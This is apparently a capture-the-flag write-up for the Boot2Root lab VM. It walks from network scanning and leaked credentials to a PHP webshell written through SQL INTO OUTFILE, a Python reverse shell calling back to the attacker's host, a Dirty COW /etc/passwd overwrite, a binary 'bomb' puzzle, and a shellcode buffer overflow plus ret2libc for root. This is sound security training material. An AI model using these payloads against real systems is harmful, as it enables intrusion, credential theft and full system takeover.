## Boot2Root

### Scanning the network

#### Find VM IP address


After starting the virtual machine, we don’t immediately know its IP address. To find it, we can scan the local network using the `nmap` tool. First, we need to determine our network address and subnet:

```
ip address
```

Then, run an nmap to scan on the subnet (replaced with the correct one from the output above):

```
nmap -sn 192.168.100.0/24

[...]
Nmap scan report for 192.168.100.107
Host is up (0.00073s latency).
Nmap scan report for 192.168.100.108
Host is up (0.00077s latency).
Nmap scan report for 192.168.100.115
[...]

```

Using `192.168.100.108` on the browser we get

![](./assets/1.png)

#### Ports and pages

```
nmap -p- 192.168.100.108

Starting Nmap 7.95 ( https://nmap.org ) at 2025-09-28 17:37 +01
Nmap scan report for 192.168.100.108
Host is up (0.0049s latency).
Not shown: 65529 closed tcp ports (conn-refused)
PORT    STATE SERVICE
21/tcp  open  ftp
22/tcp  open  ssh
80/tcp  open  http
143/tcp open  imap
443/tcp open  https
993/tcp open  imaps
```

Ports 80 and 443 are open, which indicates that a web service is running.

Let’s use a tool to investigate the possible pages available on both web services.

```
git clone https://github.com/danielmiessler/SecLists.git

[HTTP]
####################
ffuf -u http://192.168.100.108/FUZZ/ -w SecLists/Discovery/Web-Content/common.txt -mc 200,201,301,302 -s
fonts
####################

[HTTP]
####################
ffuf -u http://192.168.100.108/fonts/FUZZ -w SecLists/Discovery/Web-Content/common.txt -mc 200,201,301,302 -s
[Nothing]
####################

[HTTPS]
####################
ffuf -u https://192.168.100.108/FUZZ/ -w SecLists/Discovery/Web-Content/common.txt -mc 200,201,301,302 -s
forum
phpmyadmin
webmail
####################

[HTTPS]
####################
ffuf -u https://192.168.100.108/forum/FUZZ -w SecLists/Discovery/Web-Content/common.txt -mc 200,201,301,302 -s
images
includes
js
lang
modules
templates_c
themes
update
index
index.php
####################
```

#### Web page

![](./assets/2.png)

After browsing through some pages, we found one page has something like a password typed instead of username. Following that, there's a line indicating that the user `lmezard` logged in successfully.

![](./assets/3.png)

Try it to login in the forum.
It works!

```
user: lmezard
password: !q\]Ej?*5K5cy*AJ
```




![](./assets/4.png)
![](./assets/5.png)

Go -> lmezard -> Edit Profile
laurie@borntosec.net

With the same password we can assess to mail service of `laurie@borntosec.net` using the link `https://192.168.100.108/webmail`

![](./assets/6.png)


The Main page the squirrelMail
![](./assets/7.png)

Opening the first mail reveals another user/password for connecting to the database.
![](./assets/8.png)

Visiting `https://192.168.100.108/phpmyadmin` with these credentials

```
username: root
password: Fg-'kKXBj87E:aJ$
```

![](./assets/9.png)
![](./assets/10.png)

By examining the HTML source code of the page, we notice the appearance of the phrase `my little forum 2.3.4`, which indicates that the site is using the PHP framework called `My Little Forum` with version 2.3.4.

By vising the source code of `My Little Forum` we get an idea of the structure of source code of the website, also the appearance of the templates_c in both github and result of URL scanning above confirm that, we can also visit `https://192.168.100.108/forum/templates_c/`, it appear to have a list of php pages. 

Can we store files in the templates_c folder through SQL injection ?

![](./assets/12.png)
![](./assets/11.png)

```
var/www + forum/templates_c works

SELECT 'Hi it\'s me inside the server' INTO OUTFILE '/var/www/forum/templates_c/test.html'
```

We can write a backdoor script easily since the server serve PHP pages.

```
SELECT '<?php system($_GET["cmd"]." 2>&1"); ?>' INTO OUTFILE '/var/www/forum/templates_c/backdoor.php'
```

**What is webshell**

A webshell is a malicious script (often written in PHP, ASP, JSP, or other server-side languages) that gives an attacker remote control of a web server through a browser. Unlike the one-liner above, real malicious shells (like c99, r57, or WSO) come with a GUI in the browser. They allow browsing directories, editing files, executing commands, and even connecting to databases.

![](./assets/14.png)

#### Reverse Shell

```
https://sh3llz.com/tools/reverse-shell-generator/

Using the IP address of the host 192.168.100.2

python -c 'import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.100.2",8081));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=pty.spawn("/bin/bash");'
```

Writing the command above into `file.txt` and executing the bellow command we can run a reverse shell through the browser 

```
python3 -c "import urllib.parse, sys; print(urllib.parse.quote(sys.argv[1]))" "`cat file.txt`"

==>

python%20-c%20%27import%20socket%2Csubprocess%2Cos%2Cpty%3Bs%3Dsocket.socket%28socket.AF_INET%2Csocket.SOCK_STREAM%29%3Bs.connect%28%28%22192.168.100.102%22%2C8081%29%29%3Bos.dup2%28s.fileno%28%29%2C0%29%3B%20os.dup2%28s.fileno%28%29%2C1%29%3B%20os.dup2%28s.fileno%28%29%2C2%29%3Bp%3Dpty.spawn%28%22/bin/bash%22%29%3B%27

==> 

https://192.168.100.108/forum/templates_c/backdoor.php?cmd=python%20-c%20%27import%20socket%2Csubprocess%2Cos%2Cpty%3Bs%3Dsocket.socket%28socket.AF_INET%2Csocket.SOCK_STREAM%29%3Bs.connect%28%28%22192.168.100.2%22%2C8081%29%29%3Bos.dup2%28s.fileno%28%29%2C0%29%3B%20os.dup2%28s.fileno%28%29%2C1%29%3B%20os.dup2%28s.fileno%28%29%2C2%29%3Bp%3Dpty.spawn%28%22/bin/bash%22%29%3B%27

```

Now we have the URL ready, we need just to run the listening server in host side and requesting the URL.

```
nc -lvp 8081
OR
ncat -nvklp 8081

curl --insecure https://192.168.100.108/forum/templates_c/backdoor.php?cmd=python%20-c%20%27import%20socket%2Csubprocess%2Cos%2Cpty%3Bs%3Dsocket.socket%28socket.AF_INET%2Csocket.SOCK_STREAM%29%3Bs.connect%28%28%22192.168.100.2%22%2C8081%29%29%3Bos.dup2%28s.fileno%28%29%2C0%29%3B%20os.dup2%28s.fileno%28%29%2C1%29%3B%20os.dup2%28s.fileno%28%29%2C2%29%3Bp%3Dpty.spawn%28%22/bin/bash%22%29%3B%27
```

BOOM we are inside the server.

![](./assets/15.png)

### Dirty Cow

```
www-data@BornToSecHackMe:/var/www/forum/templates_c$ uname -a
uname -a
Linux BornToSecHackMe 3.2.0-91-generic-pae #129-Ubuntu SMP Wed Sep 9 11:27:47 UTC 2015 i686 athlon i386 GNU/Linux
```

a quick search on google linux 3.2 cve, we can find easily a famous exploit named `dirty cow`.

[https://en.wikipedia.org/wiki/Dirty_COW]()

An implementation of Dirty Cow is found in [github.com/dirtycow/dirtycow.github.io/wiki/PoCs]() choosing `dirty.c` allow us to create a new user with the root rights.

Modifying the code to change the name of the created user to root

```
cat > dirty.c << EOF
<the code>
EOF

#### 

gcc dirty.c -o dirty -lcrypt -pthread

####

www-data@BornToSecHackMe:/var/www/forum/templates_c$ ./a.out 1234
./a.out 1234
/etc/passwd successfully backed up to /tmp/passwd.bak
Please enter the new password: 1234
Complete line:
root:rotwjj.UgUkOw:0:0:pwned:/root:/bin/bash

mmap: b7fda000
madvise 0

ptrace 0
Done! Check /etc/passwd to see if the new user was created.
You can log in with the username 'root' and the password '1234'.


DON'T FORGET TO RESTORE! $ mv /tmp/passwd.bak /etc/passwd
Done! Check /etc/passwd to see if the new user was created.
You can log in with the username 'root' and the password '1234'.


DON'T FORGET TO RESTORE! $ mv /tmp/passwd.bak /etc/passwd
www-data@BornToSecHackMe:/var/www/forum/templates_c$ 

```

```
www-data@BornToSecHackMe:/var/www/forum/templates_c$ su root
su root
Password: 1234
root@BornToSecHackMe:/var/www/forum/templates_c# whoami
whoami
root
root@BornToSecHackMe:/var/www/forum/templates_c# cat /etc/passwd
cat /etc/passwd
root:rotwjj.UgUkOw:0:0:pwned:/root:/bin/bash
mon:/usr/sbin:/bin/sh
bin:x:2:2:bin:/bin:/bin/sh
sys:x:3:3:sys:/dev:/bin/sh
...

```


### Privilege escalation

#### Warm-ups

There anther way through user privilege escalation to become root. Listing the file at /home, there is a directory named LOOKATME that contains a password file.

```
$ pwd  
/home/LOOKATME
$ ls
password
$ cat password
lmezard:G!@M6f4Eatau{sF"
``` 

#### Assembling

Changing the user to lmezard works.
```
www-data@BornToSecHackMe:/home/LOOKATME$ su lmezard
su lmezard
Password: G!@M6f4Eatau{sF"

lmezard@BornToSecHackMe:/home/LOOKATME$
```

by Reading the `README` file, we discover a challenge that we need to solve in order to obtain `laurie`'s credentials. 
```
lmezard@BornToSecHackMe:~$ pwd
pwd
/home/lmezard
lmezard@BornToSecHackMe:~$ cat README
cat README
Complete this little challenge and use the result as password for user 'laurie' to login in ssh
lmezard@BornToSecHackMe:~$ ls
ls
fun  README
```

The file `fun` is an archive file, we can move it to `templates_c` directory and download it to decompress and work on it.
```
lmezard@BornToSecHackMe:~$ file fun
fun: POSIX tar archive (GNU)

cat fun > /var/www/forum/templates_c/fun.tar
```

On the host device.

```
curl --insecure  https://192.168.100.108/forum/templates_c/fun.tar --output fun.tar

tar xvf fun.tar
```

There are several `.pcap` all of which are ASCII text, each one contains a small piece of apparently C code followed by a comment at the end of the file, //filexxx, where xxx is a number.

This Python script reads the `.pcap` files and merges their contents one by one based on the number that appears in the comment.
```
import os
import re

arr = []
for file in os.listdir('./ft_fun'):
    with open(f'./ft_fun/{file}', 'r') as f:
        content = f.read()
        token = re.search(r'file(\d+)', content)
        file_number = token.group(1) if token else 'unknown'
        new_content = content.split('\n')[0:-1]
        if '' in new_content:new_content.remove('')
        arr.append((int(file_number), new_content))

arr.sort(key=lambda x: x[0])
res = ''
for item in arr:
    for line in item[1]:
        res += line + '\n'

print(res)
```

The results is a complete C code, by compile it and execute it we end up by the password of `laurie`

```
(base) ➜  tmp python3 main.py > main.c
(base) ➜  tmp gcc main.c
(base) ➜  tmp ./a.out 
MY PASSWORD IS: Iheartpwnage
Now SHA-256 it and submit
```

```
(base) ➜  tmp echo -n "Iheartpwnage" | sha256sum
330b845f32185747e4f8ca15d40ca59796035c89ea809fb5d30f4da83ecf45a4  -
```

#### The BOMB

After logging in to `laurie`'s account, we discovered another challenge: we must defuse a bomb to obtain the next password for the `thor` user.

```
ssh laurie@192.168.100.108

laurie@BornToSecHackMe:~$ ls
ls
bomb  README
laurie@BornToSecHackMe:~$ cat README
cat README
Diffuse this bomb!
When you have all the password use it as "thor" user with ssh.

HINT:
P
 2
 b

o
4

NO SPACE IN THE PASSWORD (password is case sensitive).
```

Executing bomb file

```
laurie@BornToSecHackMe:~$ file bomb
bomb: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked (uses shared libs), for GNU/Linux 2.0.0, not stripped
laurie@BornToSecHackMe:~$ ./bomb
Welcome this is my little bomb !!!! You have 6 stages with
only one life good luck !! Have a nice day!
```

There are several software tools we can use to reverse-engineer the executable and understand the underlying code that will allow us to defuse the bomb. I used `Ghidra` and `BinaryNinja` primarily, and also `Cutter`.

> Phase 1

```c
void phase_1(char *str) {
  int iVar1;
  
  iVar1 = strings_not_equal(*str,"Public speaking is very easy.");
  if (iVar1 != 0) {
    explode_bomb();
  }
  return;
}
```

> Solution

```
Public speaking is very easy.
```

> Phase 2

```c
void phase_2(char *buffer) {
  int iVar1;
  int arr[7];
  
  read_six_numbers(buffer,(int)(arr + 1));
  if (arr[1] != 1) {
    explode_bomb();
  }
  iVar1 = 1;
  do {
    if (arr[iVar1 + 1] != (iVar1 + 1) * arr[iVar1]) {
      explode_bomb();
    }
    iVar1++;
  } while (iVar1 < 6);
  return;
}
```

> Solution is the a(1) = 1 and a(n) = n * a(n-1) for 2 <= n <= 6

```
1 2 6 24 120 720
```

> Phase 3

```c
void phase_3(char *param_1) {
  int iVar1;
  char c;
  int local_10;
  char local_9;
  int local_8;
  
  iVar1 = sscanf(param_1,"%d %c %d",&local_10,&local_9,&local_8);
  if (iVar1 < 3) {
    explode_bomb();
  }
  switch(local_10) {
  case 0:
    c = 'q';
    if (local_8 != 0x309) {
      explode_bomb();
    }
    break;
  case 1:
    c = 'b';
    if (local_8 != 0xd6) {
      explode_bomb();
    }
    break;
  case 2:
    c = 'b';
    if (local_8 != 0x2f3) {
      explode_bomb();
    }
    break;
  case 3:
    c = 'k';
    if (local_8 != 0xfb) {
      explode_bomb();
    }
    break;
  case 4:
    c = 'o';
    if (local_8 != 0xa0) {
      explode_bomb();
    }
    break;
  case 5:
    c = 't';
    if (local_8 != 0x1ca) {
      explode_bomb();
    }
    break;
  case 6:
    c = 'v';
    if (local_8 != 0x30c) {
      explode_bomb();
    }
    break;
  case 7:
    c = 'b';
    if (local_8 != 0x20c) {
      explode_bomb();
    }
    break;
  default:
    c = 'x';
    explode_bomb();
  }
  if (c != local_9) {
    explode_bomb();
  }
  return;
}
```

> Solution

```
There is multiple solution to this challenge: (0, q, 777), (1, b, 214), ..., (7, b, 524)

From the hint provided at README we have to valid options: (1, b, 214), (2, b, 755) and (7, b, 524) we can try both of them latter at the end to get the password.
```

> Phase 4

```c
int func4(int nb) {  
  if (nb < 2)
    return 1;
  return func4(nb - 1) + func4(nb - 2); 
}

void phase_4(char *param_1) {
  int i;
  int nb;
  
  i = sscanf(param_1,"%d",&nb);
  if (i != 1 || nb < 1) {
    explode_bomb();
  }
  i = func4(nb);
  if (i != 0x37) {
    explode_bomb();
  }
  return;
}
```

> Solution is the Fibonacci sequence

```
9
```

> Phase 5

```c
void phase_5(char *param_1) {
  int iVar1;
  char local_c [6];
  const char str[] = "isrveawhobpnutfg";
  
  iVar1 = string_length(param_1);
  if (iVar1 != 6) {
    explode_bomb();
  }
  iVar1 = 0;
  while (iVar1 < 6) {
    local_c[iVar1] = str[param_1[iVar1] & 0xf];
    iVar1++;
  }

  iVar1 = strings_not_equal(local_c,"giants");
  if (iVar1 != 0) {
    explode_bomb();
  }
  return;
}
```

> Solution

From the code, the variable `local_c` must equal `"giants"`. `local_c` characters are taken from the `str` string by selecting positions computed as `(param_1[iVar1] & 0xf)`. The last fore `bytes` must correspond to the indices of `g, i, a, n, t, and s` in `str`: `[(X1, 15), (X2, 0), (X3, 5), (X4, 11), (X5, 13), (X6, 1)]`, `where X1..X6 ∈ [0..15]` . Let's test all possible combinations where the resulting ASCII characters are printable lowercase letters.

We know from the README file that the first character must be `o` that means `o=0x6F` => `X1=0x6`
```c
void solution_phase_5() {
  int X1, X2, X3, X4, X5;
  char str[6];

  str[0] = 'o';
  for (X1 = 0; X1 <= 15; X1++) {
    for (X2 = 0; X2 <= 15; X2++) {
      for (X3 = 0; X3 <= 15; X3++) {
        for (X4 = 0; X4 <= 15; X4++) {
          for (X5 = 0; X5 <= 15; X5++) {
            int flag = 1; 
            str[1] = (X1 << 4) | 0;
            str[2] = (X2 << 4) | 5;
            str[3] = (X3 << 4) | 11;
            str[4] = (X4 << 4) | 13;
            str[5] = (X5 << 4) | 1;
            for (int j = 1; j < 6; j++) {
              if (!(str[j] >= 'a' && str[j] <= 'z')) {
                flag = 0;
                break ;
              }
            }
            if (flag) {
              printf("%s\n", str);
            }
          }
        }
      }
    }
  }
}
```

The result is these values. We have to try them all at the end.
```
opekma
opekmq
opukma
opukmq
```

> Phase 6

```c
int32_t phase_6(char* arg1)
{
    int32_t (* esi)[0x6];
    int32_t (* var_58)[0x6] = esi;
    int32_t var_1c[0x6];
    read_six_numbers(arg1, &var_1c);
    
    for (int32_t i = 0; i <= 5; i += 1)
    {
        if (var_1c[i] - 1 > 5)
        {
            explode_bomb();
            /* no return */
        }
        
        for (int32_t j = i + 1; j <= 5; j += 1)
        {
            if (var_1c[i] == var_1c[j])
            {
                explode_bomb();
                /* no return */
            }
        }
    }
    
    int32_t var_34[0x6];
    
    for (int32_t i_1 = 0; i_1 <= 5; i_1 += 1)
    {
        void* esi_3 = &node1;
        int32_t j_1 = 1;
        
        if (1 < var_1c[i_1])
        {
            esi_3 = &node1;
            
            do
            {
                esi_3 = *(uint32_t*)((char*)esi_3 + 8);
                j_1 += 1;
            } while (j_1 < var_1c[i_1]);
        }
        
        var_34[i_1] = esi_3;
    }
    
    int32_t* esi_4 = var_34[0];
    int32_t* var_38 = esi_4;
    
    for (int32_t i_2 = 1; i_2 <= 5; i_2 += 1)
    {
        int32_t* eax_7 = var_34[i_2];
        esi_4[2] = eax_7;
        esi_4 = eax_7;
    }
    
    esi_4[2] = 0;
    int32_t i_3 = 0;
    int32_t* esi_6 = var_38;
    int32_t result;
    
    do
    {
        result = *(uint32_t*)esi_6;
        
        if (result < *(uint32_t*)esi_6[2])
        {
            explode_bomb();
            /* no return */
        }
        
        esi_6 = esi_6[2];
        i_3 += 1;
    } while (i_3 <= 4);
    
    return result;
}
```

It is hard to know what phase 6 do, because it dealt with linked list data structure and also it do some weird indexing and looping, but fortunately we can do some brute force, since the input is precise and explained 
in the code: `if (var_1c[i] - 1 > 5)` and unique to each other `if (var_1c[i] == var_1c[j])` and also greater or equal 1 `if (1 < var_1c[i_1])`

C code that will generate a permutation of {1, 2, 3, 4, 5, 6}
```c
#include <stdio.h>
#include <stdlib.h>

#define N 6

int used[N];
int perm[N];
int counter = 0;


void generate(int depth, int target) {
    if (depth == N) {
        counter++;
        if (counter == target) {
          for (int i = 0; i < N; i++) {
              printf("%d ", perm[i] + 1);
          }
          printf("\n");
        }
        return;
    }

    for (int i = 0; i < N; i++) {
        if (!used[i]) {
            used[i] = 1;        // mark number as used
            perm[depth] = i;    // place number in permutation
            generate(depth + 1, target);
            used[i] = 0;        // backtrack
        }
    }
}

int main(int ac, char **av) {

    for (int i = 0; i < N; i++) {
        used[i] = 0;
    }


    generate(0, atoi(av[1]));

    return 0;
}
```

There is 720 permutation and we care about what will succeed defusing the bomb.


```sh
echo -n > log.txt

for i in {1..720}; do
  (cat solve.txt; ./a.out $i) > tmp.txt
  ./bomb tmp.txt >> log.txt
  
  if [ $? -ne 8 ]; then
    echo "$i Yes ->" $(./a.out $i)
  fi
  # echo $i
done
```

The solve.txt file
```
Public speaking is very easy.
1 2 6 24 120 720
1 b 214
9
opekmq
```

The correct answer is 

```
laurie@BornToSecHackMe:~$ bash main.sh
405 Yes -> 4 2 6 3 1 5
```

> All the values are

```
Public speaking is very easy.
1 2 6 24 120 720
(1 b 214) Or (2 b 755) Or (7, b, 524)
9
opekmq Or opekma Or opukma Or opukmq
4 2 6 3 1 5 There was an error and the subject correct it (If the password found is 123456. The password to use is 123546) => 4 2 6 1 3 5
```

From all the possibilities this one works.

```
From the README file (NO SPACE IN THE PASSWORD (password is case sensitive))
thor password: Publicspeakingisveryeasy.126241207201b2149opekmq426135
```

#### Thor user (turtle)

There is another challenge that we have to pass to get zaz user password
```
thor@BornToSecHackMe:~$ ls
README  turtle
thor@BornToSecHackMe:~$ cat README
Finish this challenge and use the result as password for 'zaz' user.
```


There is a file called turtle that contains instructions for a turtle-graphics program. Turtle graphics produce vector drawings by moving a relative cursor over a Cartesian plane. We'll use the script below to read the instructions and see what they produce.

```
scp thor@192.168.100.108:/home/thor/turtle .
```

```py
import turtle as t
import re
content = open("turtle", "r").read().split('\n')

# screen = t.Screen()
# screen.tracer(0, 0)

t.pensize(1)
t.speed(1) 

for line in content:
    numbers = re.findall(r"\d+", line)
    if line != "" and len(numbers) == 1:
      nb = int(numbers[0])
      if line.startswith("Tourne gauche de "):
          t.left(nb)
      elif line.startswith("Avance "):
          t.forward(nb)
      elif line.startswith("Tourne droite de "):
          t.right(nb)
      elif line.startswith("Recule "):
          t.backward(nb)

print("Done")

t.mainloop()
```

![](./assets/16.png)

The turtle draw in sequence the characters S L A S H.

Using SLASH (uppercase) or slash (lowercase) as the password doesn't work. The final line in the turtle file — Can you digest the message? :) — suggests we need to process the message somehow. Trying SHA-256 as before on the message failed, but computing its MD5 hash succeeded.

```
thor@BornToSecHackMe:~$ echo -n "SLASH" | md5sum
646da671ca01bb5d84dbb5fb2238dc8e  -
thor@BornToSecHackMe:~$ su zaz
Password: 
zaz@BornToSecHackMe:~$
```

#### zaz user (binary exploitation)

Listing the files shows that `exploit_me` has the SUID bit set and is owned by root. Exploiting it will allow us to excecute shell code with root privileges.

```
zaz@BornToSecHackMe:~$ ls -l
total 5
-rwsr-s--- 1 root zaz 4880 Oct  8  2015 exploit_me
```

The call to strcpy that copies from av[1] into a local buffer will overflow if av[1] contains more bytes than the buffer space allocated. overflowing it allow us to overrite the return address and redirect the execution to injected shellcode.

```
Binary Ninja Disassembly

080483f4  55                 push    ebp {__saved_ebp}
080483f5  89e5               mov     ebp, esp {__saved_ebp}
080483f7  83e4f0             and     esp, 0xfffffff0
080483fa  81ec90000000       sub     esp, 0x90
08048400  837d0801           cmp     dword [ebp+0x8 {argc}], 0x1
08048404  7f07               jg      0x804840d

08048406  b801000000         mov     eax, 0x1
0804840b  eb29               jmp     0x8048436

0804840d  8b450c             mov     eax, dword [ebp+0xc {argv}]
08048410  83c004             add     eax, 0x4
08048413  8b00               mov     eax, dword [eax]
08048415  89442404           mov     dword [esp+0x4 {var_9c_1}], eax
08048419  8d442410           lea     eax, [esp+0x10 {str}]
0804841d  890424             mov     dword [esp {var_a0_1}], eax {str}
08048420  e8dbfeffff         call    strcpy
08048425  8d442410           lea     eax, [esp+0x10 {str}]
08048429  890424             mov     dword [esp {var_a0_2}], eax {str}
0804842c  e8dffeffff         call    puts
08048431  b800000000         mov     eax, 0x0

08048436  c9                 leave    {__saved_ebp}
08048437  c3                 retn     {__return_addr}
```

```
Binary Ninja Peseudo C

int32_t main(int32_t argc, char** argv, char** envp)
{
    if (argc <= 1)
        return 1;
    
    char str[0x80];
    strcpy(&str, argv[1]);
    puts(&str);
    return 0;
}
```

Exporting the shell code
```
export SHELLCODE=`python -c 'print "\x90" * 800 + "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\x31\xd2\xb0\x0b\xcd\x80"'`
```

```
(gdb) x/40wx *environ
0xbffff5e1:	0x4c454853	0x444f434c	0x90903d45	0x90909090
0xbffff5f1:	0x90909090	0x90909090	0x90909090	0x90909090
0xbffff601:	0x90909090	0x90909090	0x90909090	0x90909090
0xbffff611:	0x90909090	0x90909090	0x90909090	0x90909090
0xbffff621:	0x90909090	0x90909090	0x90909090	0x90909090
0xbffff631:	0x90909090	0x90909090	0x90909090	0x90909090
0xbffff641:	0x90909090	0x90909090	0x90909090	0x90909090
0xbffff651:	0x90909090	0x90909090	0x90909090	0x90909090
0xbffff661:	0x90909090	0x90909090	0x90909090	0x90909090
0xbffff671:	0x90909090	0x90909090	0x90909090	0x90909090
```

Let's pick 0xbffff651 who is located in the middle of the nops instructions. Transforme it into little endian `\x51\xf6\xff\xbf`

```
zaz@BornToSecHackMe:~$ ./exploit_me `printf '%.140d''\x51\xf6\xff\xbf'`
00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000Q���
# whoami
root
# cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/bin/sh
...
```

### Bonus

##### Ret2libc
```
--> Address of system function
(gdb) print system
$2 = {<text variable, no debug info>} 0xb7e6b060 <system>

--> Address of '/bin/sh' string
(gdb) find __libc_start_main, +999999999, "/bin/sh"
0xb7f8cc58

(gdb) x/s 0xb7f8cc58
0xb7f8cc58:	 "/bin/sh"

--> exploit

./exploit_me `printf '%.140d''\x60\xb0\xe6\xb7''SSSS''\x58\xcc\xf8\xb7'`

[padding to saved EIP][ system_addr ][ fake_ret_addr ][ arg1 (addr of "/bin/sh") ]
```